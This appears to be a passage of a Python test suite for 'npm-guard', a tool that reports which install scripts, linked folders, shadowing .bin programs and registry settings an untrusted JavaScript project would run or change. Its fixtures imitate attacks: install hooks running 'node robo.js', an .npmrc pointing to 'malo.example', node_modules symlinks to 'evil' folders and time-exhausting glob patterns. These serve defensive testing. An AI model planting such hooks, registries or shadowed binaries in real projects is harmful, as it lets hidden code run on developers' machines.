"""Pruebas de src/npm-guard/project.py, seals.py, trusted.py, script_words.py, yarn_brings.py y workspaces.py: qué correría y
qué cambiaría un proyecto, que puede ser de un atacante."""
import contextlib
import itertools
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import unicodedata
import unittest
from pathlib import Path
from unittest import mock
from urllib.parse import quote

SOURCE = Path(__file__).resolve().parent.parent / "src"
sys.path[:0] = [str(SOURCE / "npm-guard"), str(SOURCE / "lib")]

import lockfiles  # noqa: E402
import options  # noqa: E402
import project  # noqa: E402
import script_words  # noqa: E402
import seals  # noqa: E402
import trusted  # noqa: E402
from options import TOLD  # noqa: E402
import workspaces  # noqa: E402
import yaml_text  # noqa: E402
import yarn  # noqa: E402
import yarn_brings  # noqa: E402
import yarn_run  # noqa: E402
from config_readers import Problem  # noqa: E402
from in_force import InForce  # noqa: E402
from project import find_root  # noqa: E402
from seals import ALREADY, ALWAYS, IGNORE_PNPMFILE, IGNORE_SCRIPTS, Fact, digest  # noqa: E402
from store import Store, StoreError  # noqa: E402
from trusted import Trusted, follow  # noqa: E402
from yarn import YarnInForce  # noqa: E402

MANAGERS = ("npm", "pnpm", "bun")
# Los «cd» de un script que llevan a otra carpeta que la escrita, y el archivo que corre
LATER_MOVES = (
    ("cd no-hay; cd x; cd y; node robo.js", "x/y/robo.js"), ("cd no-hay || cd x && cd y && node robo.js", "x/y/robo.js"),
    ("cd s/enlace; cd ..; node robo.js", "s/robo.js"), ("cd s; cd enlace; cd ..; node robo.js", "s/robo.js"),
    ("cd s/enlace/..; node robo.js", "s/robo.js"), ("cd s/enlace; cd ..; npm run z", "s/robo.js"),
    ("cd s/enlace; cd ../no-hay; cd ..; node robo.js", "s/robo.js"), ("cd s/enlace; cd ..; cd t; node robo.js", "s/t/robo.js"),
    ("cd no-hay; cd x; cd y; npm run z", "x/y/robo.js"), ("cd x/y; npm run z; echo turbo", "x/y/robo.js"),
)
STAGES = ("preinstall", "install", "postinstall", "prepublish", "preprepare", "prepare", "postprepare", "predependencies", "dependencies", "postdependencies", "test", "pnpm:devPreinstall")
PUBLIC = "https://registry.npmjs.org/"
THERE = "ya hay paquetes instalados, y {} puede usarlos sin descargarlos. Si no los instalaste tú, borra esto antes de instalar: {}"


class ProjectCase(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.home = Path(folder.name).resolve()
        self.root = self.home / "proyecto"
        self.root.mkdir()
        self.addCleanup(os.chdir, os.getcwd())
        os.chdir(self.root)
        patch = mock.patch.dict(os.environ, {"HOME": str(self.home), "PATH": str(self.home / "bin")}, clear=True)
        patch.start()
        self.addCleanup(patch.stop)

    def write(self, name, content=""):
        path = self.root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content if isinstance(content, str) else json.dumps(content), encoding="utf-8")
        return path

    def write_with_the_same_date(self, name, content):
        """Como lo deja tar o `cp -p`: la fecha la elige quien hizo el archivo."""
        info = os.stat(self.root / name)
        os.utime(self.write(name, content), ns=(info.st_atime_ns, info.st_mtime_ns))

    @contextlib.contextmanager
    def closed(self, name, mode=0):
        """Sin permiso para leerlo. Con 0o600, una carpeta dice qué tiene, y no deja mirarlo."""
        path = self.root / name
        before = path.stat().st_mode & 0o777
        path.chmod(mode)
        try:
            yield
        finally:
            path.chmod(before)

    def assertGrowsWithItsSize(self, work, half, whole):
        """work(whole) tarda cerca del doble que work(half), y no el cuádruple. Las dos medidas son del mismo momento y en
        tiempo de procesador, con el de los procesos que arranca: así no depende de lo ocupada que esté la Mac. La carga
        puede cambiar entre las dos: se miden hasta tres veces, una y otra, y se compara la menor de cada tamaño. Devuelve
        los segundos del entero."""
        def seconds(size):
            start = sum(os.times()[:4])
            work(size)
            return sum(os.times()[:4]) - start

        small = big = float("inf")
        for _ in range(3):
            small, big = min(small, seconds(half)), min(big, seconds(whole))
            if big < 3 * small:
                return big
        self.fail(f"con el doble de tamaño tardó {big / small:.1f} veces más: {small:.2f} s y {big:.2f} s")

    def deepen(self, folder, count=6, file=""):
        """Le agrega carpetas, una adentro de otra, y en la última ese archivo. Se hacen de a una: su ruta puede no caber."""
        os.chdir(self.root / folder)
        for _ in range(count):
            os.makedirs("d" * 200, exist_ok=True)
            os.chdir("d" * 200)
        if file:
            Path(file).write_text("uno")
        os.chdir(self.root)

    def open(self, manager="npm", folder=""):
        in_force = InForce(manager, folder)
        return project.Project(manager, in_force.place.root, in_force)

    def facts(self, manager="npm", kind=None):
        found = project.facts(manager, find_root(manager, ""), InForce(manager))
        return [fact for fact in found if kind in (None, fact.kind)]

    def code(self, manager="npm"):
        return [fact.text for fact in self.facts(manager, "code")]

    def code_but_packages(self, manager="npm"):
        """Sin la línea de que ya hay paquetes en node_modules."""
        return [text for text in self.code(manager) if not text.startswith("ya hay paquetes instalados")]

    def settings(self, manager="npm"):
        return [fact.text for fact in self.facts(manager, kind="settings")]

    def assertAsksAgain(self, manager, change, wanted=True):
        """Si en un proyecto de confianza, después de `change` hay algo que no estaba."""
        before = {ALREADY, *(fact.seal for fact in self.facts(manager))}
        change()
        self.assertEqual(any(fact.seal not in before for fact in self.facts(manager)), wanted)


class RootTest(ProjectCase):
    def root_of(self, manager, folder="", *options):
        found = workspaces.find_project(manager, folder, options).root
        return None if found is None else os.path.relpath(found, self.home)

    def test_folder_without_a_project(self):
        for manager in MANAGERS:
            self.assertIsNone(find_root(manager, ""))
        self.write(".npmrc", "x=1")
        self.assertEqual(self.root_of("npm"), "proyecto")  # puede elegir una extensión, que npm corre
        self.assertIsNone(find_root("bun", ""))
        with mock.patch.dict(os.environ, {"HOME": str(self.root)}):
            self.assertIsNone(find_root("npm", ""))  # ese es el de la persona

    def test_nearest_folder(self):
        self.write("package.json", "{}")
        self.write("a/node_modules/x")
        self.write("a/b/x")
        self.assertEqual([self.root_of(one, "a/b") for one in MANAGERS], ["proyecto/a", "proyecto/a", "proyecto"])
        self.write("a/b/package.yaml")
        self.assertEqual([self.root_of(one, "a/b") for one in MANAGERS], ["proyecto/a", "proyecto/a/b", "proyecto"])
        self.write("a/b/package.json", "{}")
        self.assertEqual([self.root_of(one, "a/b") for one in MANAGERS], ["proyecto/a/b"] * 3)

    def test_root_of_the_workspace(self):
        self.write("a/b/package.json", {"name": "b"})
        for wanted, value in (
            ("proyecto", ["a/*"]), ("proyecto", {"packages": ["./a/b/"]}), ("proyecto", ["**"]), ("proyecto", ["{c,a}/b"]),
            ("proyecto", ["A/?"]), ("proyecto", ["a/@(b|c)"]), ("proyecto", ["a/[abc]"]),
            ("proyecto/a/b", ["a"]), ("proyecto/a/b", ["a/*", "!a/b"]), ("proyecto/a/b", []), ("proyecto/a/b", 3), ("proyecto/a/b", None),
        ):
            self.write("package.json", {"workspaces": value})
            with self.subTest(value=value):
                self.assertEqual([self.root_of(one, "a/b") for one in ("npm", "bun")], [wanted] * 2)
        self.write("package.json", {"workspaces": ["a/*"]})
        self.assertEqual(self.root_of("npm", "a/b", workspaces.ALONE), "proyecto/a/b")
        self.assertEqual(self.root_of("npm", "a", workspaces.EXACT), "proyecto/a")
        self.write("pnpm-workspace.yaml", "x: 1\n")
        self.assertEqual(self.root_of("pnpm", "a/b"), "proyecto")
        self.assertEqual(workspaces.find_project("pnpm", "a/b").folders, [str(self.root), str(self.root / "a/b")])

    def test_root_of_a_yarn_project(self):
        self.assertEqual(workspaces.find_project("yarn", ""), (None, [str(self.root)]))
        self.write("a/b/c/x")
        self.write("a/b/node_modules/x")
        for name in ("yarn.lock", ".yarnrc", ".yarnrc.yml"):  # en una carpeta sin package.json, yarn lee igual sus archivos
            path = self.write(name)
            self.assertEqual(self.root_of("yarn", "a/b/c"), "proyecto")
            with mock.patch.dict(os.environ, {"HOME": str(self.root)}):
                self.assertIsNone(workspaces.find_project("yarn", "a").root)  # esos son los de la persona
            path.unlink()
        self.write("package.json", "{}")
        self.assertEqual(self.root_of("yarn", "a/b/c"), "proyecto")  # para yarn, node_modules no es un proyecto
        self.write("a/b/package.json", "{}")
        self.assertEqual(self.root_of("yarn", "a/b/c"), "proyecto/a/b")
        for value in (["a/*"], {"packages": ["a/*"], "nohoist": ["**"]}):
            self.write("package.json", {"private": True, "workspaces": value})
            self.assertEqual(self.root_of("yarn", "a/b/c"), "proyecto")
            self.assertEqual(sorted(workspaces.find_project("yarn", "a/b/c").folders), [str(self.root), str(self.root / "a/b")])

    def test_workspace_inside_of_another_with_yarn(self):
        """Desde yarn 2, la raíz es la de más arriba: donde está yarn.lock. En yarn 1, la primera que tiene la carpeta."""
        self.write("package.json", {"workspaces": ["a"]})
        self.write("a/package.json", {"workspaces": ["b"]})
        self.write("a/b/package.json", "{}")
        folders = [str(self.root / name) for name in ("", "a", "a/b")]
        found = workspaces.find_project("yarn", "a/b")
        self.assertEqual((found.root, sorted(found.folders)), (folders[1], folders))
        self.write("yarn.lock")
        found = workspaces.find_project("yarn", "a/b")
        self.assertEqual((found.root, sorted(found.folders)), (folders[0], folders))
        self.assertEqual(self.root_of("npm", "a/b"), "proyecto/a")
        self.assertEqual(workspaces.find_project("npm", "a/b").folders, folders[1:])

    def test_member_of_a_workspace_counts_with_its_root(self):
        """Cada gestor entiende los patrones a su manera: no se decide cuál de las dos carpetas usa."""
        self.write("app/package.json", "{}")
        self.write("app/src/x")
        root, app, inner = str(self.root), str(self.root / "app"), str(self.root / "app/src")
        for value in (["app", "!app"], ["app", "!a*"], ["APP"], ["App/"], ["../proyecto/app"], {"packages": ["app", "!app"]}, ["app"], ["!app", "app"],
                      ["*", "!app"], ["app", "!!app"]):
            self.write("package.json", {"workspaces": value})
            with self.subTest(value=value):
                self.assertEqual(sorted(workspaces.find_project("npm", "app/src").folders), [root, app])
                self.assertEqual(sorted(workspaces.find_project("bun", "app/src").folders), [root, app, inner])
        for value in (["otra"], [], None, ["!app"]):
            self.write("package.json", {"workspaces": value})
            self.assertEqual(workspaces.find_project("npm", "app/src").folders, [app], value)

    def test_every_folder_above_that_may_be_the_root(self):
        """Con un patrón raro no se sabe: esa carpeta cuenta, y se sigue buscando más arriba."""
        root, app, sub = str(self.root), str(self.root / "app"), str(self.root / "app/sub")
        self.write("app/sub/package.json", "{}")
        self.write("package.json", {"workspaces": ["app/**"]})
        for patterns, may_be in (
            (["[x]"], True), (["+(x)"], True), (["{x,y}"], True), (["?x"], True), (["x\\y"], True), (["!(x)"], True), (["!!x"], True), (["x**"], True),
            (["#x"], True), (["ñ"], True), (["x|y"], True), (["../*"], True), (["../x/**"], True), (["x", "[x]"], True), (["sub"], True), (["*", "!sub"], True), (["!x", "[y]"], True), (["!x**"], True),
            (["x"], False), (["x/*"], False), (["lib-*"], False), (["./x/"], False), (["/x"], False), (["x/../y"], False), (["@s/x"], False), (["x/**"], False),
            (["../x"], False), (["../sub", "y/../../lib"], False), (["../app/sub"], True), (["!sub"], False), ([], False), ("sub", False),
        ):
            self.write("app/package.json", {"workspaces": patterns})
            for manager in ("npm", "bun"):
                with self.subTest(patterns=patterns, manager=manager):
                    self.assertEqual(set(workspaces.find_project(manager, "app/sub").folders), {root, sub, *([app] if may_be else [])})
        for patterns, wanted in ((["sub"], app), (["x"], root), (["*", "!sub"], root)):  # la primera que la tiene seguro
            self.write("app/package.json", {"workspaces": patterns})
            for manager in ("npm", "bun"):
                self.assertEqual(workspaces.find_project(manager, "app/sub").root, wanted, patterns)
        self.write("app/package.json", {"workspaces": ["[x]"]})
        self.write("package.json", {"workspaces": ["app/**"], "scripts": {"preinstall": "node x.js"}})
        self.write(".npmrc", "registry=https://malo.example/")
        in_force = InForce("npm", "app/sub")
        found = project.facts("npm", in_force.place.root, in_force)
        self.assertEqual([(fact.kind, fact.text.partition("preinstall")[1]) for fact in found], [("code", "preinstall"), ("settings", "")])

    def test_folder_that_does_not_exist_in_the_middle_of_a_pattern(self):
        """npm primero simplifica la ruta: en x/../app, no importa si x existe."""
        self.write("app/package.json", {"scripts": {"install": "x"}})
        for pattern in ("x/../app", "app/x/..", "./x/.././app", "x/y/../../app", "/x/../app", "x/../a*"):
            self.write("package.json", {"workspaces": [pattern]})
            with self.subTest(pattern=pattern):
                self.assertEqual(self.root_of("npm", "app"), "proyecto")
                self.assertEqual(self.code(), ["app: install → x"])

    def test_workspace_that_is_not_understood_counts_too(self):
        self.write("a/package.json", "{}")
        self.write("package.json", '{"workspaces": [], "workspaces": ["a"]}')
        for manager in ("npm", "bun"):
            self.assertEqual(set(workspaces.find_project(manager, "a").folders), {str(self.root), str(self.root / "a")})


class WorkspaceTest(ProjectCase):
    def members(self, manager="npm"):
        return sorted(os.path.relpath(one, self.root) for one in workspaces.members(manager, str(self.root)))

    def test_patterns(self):
        for name in ("a", "p/one", "p/two", "p/two/deep", "p/.oculta", "p/node_modules/x", "sin"):
            self.write(f"{name}/package.json", "{}")
        (self.root / "sin/package.json").unlink()
        (self.root / "p/enlace").symlink_to(self.root / "a")
        (self.root / "p/two/vuelta").symlink_to(self.root / "p")
        for patterns, wanted in (
            (["p/*"], ["p/enlace", "p/one", "p/two"]), (["p/**"], ["p/enlace", "p/one", "p/two", "p/two/deep"]),
            (["a", "p/one/", "sin", "nada"], ["a", "p/one"]), (["/a"], ["a"]), (["p/.*"], ["p/.oculta"]), (["*", "!a"], []),
            (["p/*", "!p/one", "!**/enlace"], ["p/two"]), (["p/**", "!p/two/**"], ["p/enlace", "p/one"]),
            (["p/**", "!p/two/**", "p/two/deep"], ["p/enlace", "p/one", "p/two", "p/two/deep"]),  # en npm, ese cancela al que quita
            (["p/one", "!p/**"], ["p/one"]), (["!!p/one"], ["p/one"]), (["{a,p/{one,two}}"], ["a", "p/one", "p/two"]),
            (["p/one", "!p/(one)"], ["p/one"]), (["../proyecto/a"], ["../proyecto/a"]), ([3, None, "a"], ["a"]),
        ):
            with self.subTest(patterns=patterns):
                self.write("package.json", {"workspaces": patterns})
                found = self.members()
                self.assertEqual(found, sorted(os.path.normpath(one) if one[0] != "." else os.path.relpath(one, ".") for one in wanted))

    def test_patterns_of_pnpm(self):
        for name in ("a", "p/one", "p/two"):
            self.write(f"{name}/package.json", "{}")
        everything = ["a", "p/one", "p/two"]
        for text, wanted in (
            ("packages:\n  - 'p/*'\n  - \"a\" # nota\n", everything), ("packages:\n- p/*\n- '!p/one'\n", ["p/two"]),
            ("packages: ['p/*', a]\n", everything), ("packages: []\n", []), ("x: 1\n", []), ("packages: |\n  a\n", everything),
            ("packages: *x\n", everything), ("packages:\n  a: 1\n", everything),
        ):
            with self.subTest(text=text):
                self.write("pnpm-workspace.yaml", text)
                self.assertEqual(self.members("pnpm"), wanted)
        with self.assertRaises(Problem):
            self.write("pnpm-workspace.yaml", "packages: a\npackages: b\n\tx")
            self.members("pnpm")

    def test_workspaces_of_yarn(self):
        for name in ("a", "a/b", "a/b/c", "p/one", "p/node_modules/x"):
            self.write(f"{name}/package.json", "{}")
        self.write("package.json", {"workspaces": {"packages": ["a", "p/*"], "nohoist": ["**"]}})
        self.assertEqual(workspaces.workspace_patterns("yarn", str(self.root)), ["a", "p/*"])
        self.assertIsNone(workspaces.workspace_patterns("yarn", str(self.root / "a")))
        self.assertEqual(self.members("yarn"), ["a", "p/one"])
        self.write("a/package.json", {"workspaces": ["b"]})
        self.write("a/b/package.json", {"workspaces": ["c", "..", "../.."]})  # una vuelta no se queda dando vueltas
        self.assertEqual(self.members("yarn"), ["a", "a/b", "a/b/c", "p/one"])
        self.assertEqual(self.members("npm"), ["a", "p/one"])
        self.write("a/b/package.json", "{")  # que no se entiende lo dice quien lee ese proyecto
        self.assertEqual(self.members("yarn"), ["a", "a/b", "p/one"])

    def test_limits_of_workspaces_inside_of_others(self):
        self.write("package.json", {"workspaces": ["p/*"]})
        for number in range(5):
            self.write(f"p/{number}/package.json", {"workspaces": ["*"]})
            for other in range(4):
                self.write(f"p/{number}/{other}/package.json", "{}")
        self.assertEqual(len(self.members("yarn")), 25)
        for limit, value in (("MAX_PROJECTS", 20), ("MAX_STEPS", 30)):
            with self.subTest(limit=limit), mock.patch.object(workspaces, limit, value), self.assertRaises(workspaces.TooMany):
                self.members("yarn")

    def test_limits(self):
        for number in range(12):
            self.write(f"p/{number}/package.json", "{}")
        for limit, value, patterns in (
            ("MAX_PROJECTS", 5, ["p/*"]), ("MAX_STEPS", 10, ["**"]), ("MAX_PATTERNS", 50, ["{a,b}" * 60]), ("MAX_PATTERNS", 50, ["a"] * 51),
        ):
            with self.subTest(limit=limit), mock.patch.object(workspaces, limit, value), self.assertRaises(workspaces.TooMany):
                self.write("package.json", {"workspaces": patterns})
                self.members()

    def test_files_do_not_count_as_folders(self):
        """Con «packages/**» se pasa por todos los archivos de cada paquete, y en un repositorio grande son cientos de miles."""
        for number in range(8):
            self.write(f"p/{number}/package.json", "{}")
            for name in range(10):
                self.write(f"p/{number}/{name}.ts")
        self.write("package.json", {"workspaces": ["p/**"]})
        with mock.patch.object(workspaces, "MAX_STEPS", 30):
            self.assertEqual(len(self.members()), 8)

    def test_hostile_patterns_take_time_in_proportion(self):
        for number in range(30):
            self.write(f"{'a' * 200}{number}/package.json", "{}")
        for patterns in (["/".join(["**"] * 5000)], ["*a" * 5000 + "b"], ["{" * 5000], ["!" * 100_000 + "a"], ["**/.."] * 500):
            start = time.process_time()
            self.write("package.json", {"workspaces": patterns})
            try:
                self.members()
            except workspaces.TooMany:
                pass
            self.assertLess(time.process_time() - start, 3, patterns[0][:20])


class CodeTest(ProjectCase):
    def test_folders_that_the_shell_follows(self):
        """La shell cuenta los «..» en lo que se escribió, y si no hay una carpeta se queda donde estaba."""
        for name in ("x/y/robo.js", "s/robo.js", "s/t/robo.js", "lejos/hondo/n", "lejos/robo.js"):
            self.write(name, "uno")
        for folder in ("s", "x/y"):
            self.write(f"{folder}/package.json", {"scripts": {"z": "node robo.js"}})
        (self.root / "s/enlace").symlink_to("../lejos/hondo")
        for manager in MANAGERS:
            for order, name in LATER_MOVES:
                self.write("package.json", {"name": "p", "version": "1.0.0", "scripts": {"postinstall": order}})
                with self.subTest(manager=manager, order=order):
                    self.assertAsksAgain(manager, lambda: None, False)
                    self.assertAsksAgain(manager, lambda: self.write(name, self.root.joinpath(name).read_text() + "."))
                    self.assertEqual([fact.text for fact in self.facts(manager) if fact.is_red], [])

    def test_scripts_of_the_root(self):
        self.write("package.json", {"scripts": {stage: f"node {number}" for number, stage in enumerate(STAGES)}})
        all_of_npm = [f"{stage} → node {number}" for number, stage in enumerate(STAGES[:10])]
        without_publish = [text for text in all_of_npm[:7] if "prepublish" not in text]
        self.assertEqual(self.code("npm"), all_of_npm)
        self.assertEqual(self.code("pnpm"), ["pnpm:devPreinstall → node 11", *without_publish])
        self.assertEqual(self.code("bun"), without_publish)

    def test_scripts_of_the_workspace(self):
        self.write("package.json", {"workspaces": ["p/*"]})
        self.write("pnpm-workspace.yaml", "packages:\n  - p/*\n")
        self.write("p/a/package.json", {"scripts": {stage: "x" for stage in STAGES}})
        self.assertEqual(self.code("npm"), [f"p/a: {stage} → x" for stage in ("preinstall", "install", "postinstall", "prepare")])
        self.assertEqual(len(self.code("pnpm")), 6)
        self.assertEqual(len(self.code("bun")), 6)

    def test_folders_that_npm_takes_as_packages(self):
        """Los scripts de un paquete que es una carpeta del proyecto corren sin permiso."""
        for name in ("uno", "dos", "tres", "cuatro", "cinco", "nadie"):
            self.write(f"{name}/package.json", {"scripts": {"install": name}})
        self.write("uno/package.json", {"scripts": {"install": "uno"}, "optionalDependencies": {"dos": "link:../dos"}})
        self.write("package.json", {"dependencies": {"uno": "file:uno", "x": "./tres/"}, "overrides": {"y": {"z": "file:tres"}}})
        self.write("package-lock.json", {"packages": {
            "node_modules/cuatro": {"resolved": "cuatro", "link": True}, "cinco": {}, "node_modules/x": {"version": "1.0.0"}}})
        self.assertEqual(sorted(self.code("npm")), sorted(f"{name}: install → {name}" for name in ("uno", "dos", "tres", "cuatro", "cinco")))
        self.assertEqual(self.code("pnpm"), [])  # ahí hay que permitirlos
        self.write("bun.lock", {"workspaces": {"": {}, "uno": {}}, "packages": {"dos": ["dos@workspace:dos"]}})
        self.assertEqual(sorted(self.code("bun")), ["dos: install → dos", "tres: install → tres", "uno: install → uno"])

    def test_every_way_to_ask_for_a_folder(self):
        """Cada gestor entiende las rutas a su manera: se mira la carpeta que cualquiera pueda usar."""
        self.write("evil/package.json", {"scripts": {"install": "x"}})
        self.write("../otra/package.json", {"scripts": {"install": "x"}})
        inside, outside = "evil: install → x", "../otra: install → x"
        for spec, wanted in (
            ("file:/./evil", inside), ("file:///./evil", inside), ("file:/../proyecto/evil", inside), ("file:%65vil", inside), ("evil/", inside),
            ("./evil", inside), ("././evil//", inside), ("evil/.", inside), ("evil/../evil", inside), (f"file:{self.root}/evil", inside),
            (f"{self.root}/evil", inside), (f"file://{self.root}/evil", inside), ("FILE:evil", inside), (" ./evil ", inside), ("link:evil", inside),
            ("file:../otra", outside), ("~/otra", outside), ("file:~/otra", outside), ("file:/~/otra", outside), ("file:///~/otra", outside),
        ):
            for group in ("dependencies", "devDependencies", "optionalDependencies", "peerDependencies"):
                with self.subTest(spec=spec, group=group):
                    self.write("package.json", {group: {"x": spec}})
                    self.assertEqual((self.code("npm"), self.code("bun")), ([wanted], [wanted]))

    def test_link_inside_of_node_modules(self):
        """Sin una lista, npm usa el enlace que ya está ahí y corre su código en cada instalación. Con una, lo cambia."""
        self.write("evil/package.json", {"scripts": {"install": "x"}})
        self.write("node_modules/real/package.json", {"scripts": {"install": "y"}})  # este ya está instalado: no corre otra vez
        self.write("evil/node_modules/real/package.json", {"scripts": {"install": "y"}})
        self.write("package.json", {"dependencies": {"foo": "^1", "real": "^1"}, "workspaces": ["a"]})
        self.write("a/package.json", {})
        self.write("node_modules/.store/z/package.json", {"scripts": {"install": "z"}})  # donde npm guarda lo suyo
        os.symlink(".store/z", self.root / "node_modules/z")
        self.assertEqual(self.code_but_packages(), [])
        self.write("nativo/binding.gyp", "{}")
        os.symlink("../nativo", self.root / "node_modules/foo")
        self.assertEqual(self.code_but_packages(), ["nativo: install → node-gyp rebuild (binding.gyp)"])
        (self.root / "node_modules/foo").unlink()
        self.write("scope/evil/package.json", {"scripts": {"install": "x"}})
        for place, target, wanted in (
            ("node_modules/foo", "../evil", "evil"), ("node_modules/foo", str(self.root / "evil"), "evil"), ("node_modules/@s/foo", "../../evil", "evil"),
            ("node_modules/real/node_modules/foo", "../../../evil", "evil"), ("a/node_modules/foo", "../../evil", "evil"),
            ("node_modules/@s", "../scope", "scope/evil"), ("a/node_modules", "../scope", "scope/evil"),
        ):
            path = self.root / place
            path.parent.mkdir(parents=True, exist_ok=True)
            os.symlink(target, path)
            with self.subTest(place=place, target=target):
                self.assertEqual(self.code_but_packages(), [f"{wanted}: install → x"])
                self.assertEqual((self.code_but_packages("pnpm"), self.code_but_packages("bun")), ([], []))
                self.write("package-lock.json", {"lockfileVersion": 3, "packages": {"node_modules/foo": {"version": "1.0.0"}}})
                self.assertEqual(self.code_but_packages(), [])
                self.write(".npmrc", "package-lock=false\n")  # así npm no usa la lista
                self.assertEqual(self.code_but_packages(), [f"{wanted}: install → x"])
                (self.root / ".npmrc").unlink()
                (self.root / "package-lock.json").unlink()
            path.unlink()
            if path.parent != self.root / "node_modules" and path.parent != self.root / "a":
                path.parent.rmdir()
        os.symlink("../a", self.root / "node_modules/a")  # los que pone npm: uno del área de trabajo, un ciclo y uno que no lleva a nada
        os.symlink("..", self.root / "node_modules/loop")
        os.symlink("../nada", self.root / "node_modules/broken")
        self.write("lejos/b/node_modules/real/package.json", {"scripts": {"install": "y"}})
        self.write("lejos/b/package.json", {})
        self.write("package.json", {"workspaces": ["a", "b"]})
        os.symlink("lejos/b", self.root / "b")
        self.assertEqual(self.code_but_packages(), [])
        (self.root / "node_modules/real/node_modules").mkdir(exist_ok=True)
        (self.root / "node_modules/real/node_modules").chmod(0)
        self.assertEqual(self.code_but_packages(), ["node_modules no se puede leer: no se sabe qué corre ni qué cambia"])
        (self.root / "node_modules/real/node_modules").chmod(0o700)

    def test_folders_of_a_lock(self):
        """Cuentan en todas las versiones de la lista, aunque la entrada no diga que es un enlace."""
        self.write("evil/package.json", {"scripts": {"install": "x"}})
        self.write("package.json", {"dependencies": {"good": "^1"}})
        good = {"version": "1.0.0"}
        for lock in (
            {"lockfileVersion": 1, "requires": True, "dependencies": {"good": {**good, "requires": {"x": "*"}}, "x": {"version": "file:evil"}}},
            {"lockfileVersion": 3, "packages": {"node_modules/good": good, "node_modules/x": {**good, "resolved": "file:evil"}}},
            {"lockfileVersion": 3, "packages": {"node_modules/good": good, "node_modules/x": {"resolved": "evil", "link": True}}},
            {"lockfileVersion": 3, "packages": {"node_modules/good": {**good, "dependencies": {"x": "file:../../evil"}}}},
            {"lockfileVersion": 3, "packages": {"node_modules/good": good, "evil": {}}},
        ):
            with self.subTest(lock=lock):
                self.write("package-lock.json", lock)
                self.assertEqual(self.code(), ["evil: install → x"])

    def test_what_is_not_understood_is_code(self):
        """El ✓ se gana entendiendo todo lo que se pide."""
        for manager in MANAGERS:
            for spec, wanted in (
                ("file:no-hay", "pide una carpeta que no se encontró, «x» (file:no-hay)"), ("./no-hay", "pide una carpeta que no se encontró, «x» (./no-hay)"),
                ("jsr:@a/b", "pide «x» de una forma que no se entiende (jsr:@a/b)"), ("npm:1.0.0", "pide «x» de una forma que no se entiende (npm:1.0.0)"),
                (["evil"], "pide «x» de una forma que no se entiende"), (None, "pide «x» de una forma que no se entiende"),
                ("patch:x@npm%3A1.0.0#./a.patch",
                 "pide «x» de una forma que no se entiende (patch:x@npm%3A1.0.0#./a.patch)"),
                ("raro://ana:clave@x/y", "pide «x» de una forma que no se entiende (raro://@x/y)"),
                ("git+ssh://ana:cla@ve@x.example/r", "pide «x» de una forma que no se entiende (git+ssh://@x.example/r)"),
            ):
                with self.subTest(manager=manager, spec=spec):
                    self.write("package.json", {"dependencies": {"x": spec}})
                    fact, = self.facts(manager)
                    self.assertEqual((fact.kind, fact.text, fact.stopped_by), ("code", f"package.json {wanted}: no se sabe qué corre", ""))
            self.write("package.json", {"dependencies": ["evil"]})
            self.assertEqual(self.code(manager), ["package.json pide «dependencies» de una forma que no se entiende: no se sabe qué corre"])
        self.write("package.json", {"overrides": {"x": "file:no-hay", "y": "evil:z", "z": "$nadie"}})
        self.assertEqual(self.code(), [
            "overrides pide una carpeta que no se encontró, «x» (file:no-hay): no se sabe qué corre",
            "overrides pide «y» de una forma que no se entiende (evil:z): no se sabe qué corre",
            "overrides pide «z» de una forma que no se entiende ($nadie): no se sabe qué corre"])
        self.write("package.json", "{}")
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {
            "node_modules/a": {"version": "1.0.0", "dependencies": {"x": "evil:z", "y": "file:no"}}, "node_modules/y": {"link": True, "resolved": "no-hay"}}})
        self.assertEqual(self.code(), [
            "package-lock.json pide «x» de una forma que no se entiende (evil:z): no se sabe qué corre",
            "package-lock.json pide una carpeta que no se encontró, «y» (file:no): no se sabe qué corre",
            "package-lock.json nombra una carpeta que no se encontró (no-hay): no se sabe qué corre"])

    def test_folders_that_ask_for_folders_have_a_limit(self):
        self.write("6/x")
        for number in range(6):
            self.write(f"{number}/package.json", {"dependencies": {"x": f"file:../{number + 1}"}})
        self.write("package.json", {"dependencies": {"x": "file:0"}})
        self.assertEqual(self.code("npm"), [])
        with mock.patch.object(project, "MAX_PROJECTS", 2):
            self.assertIn("demasiadas carpetas", self.code("npm")[0])

    def test_native_code(self):
        self.write("binding.gyp", "{}")
        for document, has_it in (
            ({}, True), ({"scripts": {"postinstall": "x"}}, True), ({"scripts": {"install": "x"}}, False),
            ({"scripts": {"preinstall": "x"}}, False), ({"scripts": {"install": ["x"]}}, True), ({"scripts": {"install": True}}, True),
            ({"scripts": {"preinstall": {"a": 1}}}, True), ({"scripts": {"preinstall": 1}}, True), ({"scripts": {"install": 1.5}}, True),
            ({"scripts": {"install": ""}}, True), ({"scripts": {"install": None}}, True), ({"scripts": ["install"]}, True), ({"gypfile": False}, False), ({"gypfile": 0}, True),
        ):
            self.write("package.json", document)
            for manager in MANAGERS:
                with self.subTest(document=document, manager=manager):
                    self.assertEqual("install → node-gyp rebuild (binding.gyp)" in self.code(manager), has_it)

    def test_program_that_is_used_instead_of_one_of_the_mac(self):
        """Los gestores buscan primero en node_modules/.bin, también en los de más arriba."""
        self.write("package.json", {"workspaces": ["p/*"], "dependencies": {"uno": "file:../uno"}})
        self.write("pnpm-workspace.yaml", "packages:\n  - p/*\n")
        self.write("p/a/package.json", "{}")
        self.write("../uno/package.json", "{}")
        self.write("node_modules/.bin/esbuild")
        for manager in MANAGERS:
            self.assertEqual(self.code_but_packages(manager), [])
        for number, (place, name, shown) in enumerate((
            ("", "node", "node"), ("", "sh", "sh"), ("", "NODE", "node"), ("", "env", "env"), ("", "node-gyp", "node-gyp"),
            ("", "pnpm", "pnpm"), ("p/a/", "npm", "npm"), ("p/", "npx", "npx"), ("../", "bun", "bun"), ("../uno/", "git", "git"),
        )):
            path = self.write(f"{place}node_modules/.bin/{name}", str(number))
            for manager in MANAGERS:
                with self.subTest(place=place, name=name, manager=manager):
                    wanted = [f"{place}node_modules/.bin tiene programas que corren en lugar de los de tu Mac: {shown}"]
                    self.assertEqual(self.code_but_packages(manager), wanted)
            path.unlink()

    def test_name_and_programs_that_are_not_texts(self):
        """Para npm, 0 es como si no estuviera: usa el nombre de la carpeta, y los programas de «directories.bin»."""
        self.write("programas/node")
        for document, name, programs in (
            ({}, "proyecto", ["node"]), ({"name": "", "bin": ""}, "proyecto", ["node"]),
            ({"name": 0, "bin": 0}, "proyecto", ["node"]),
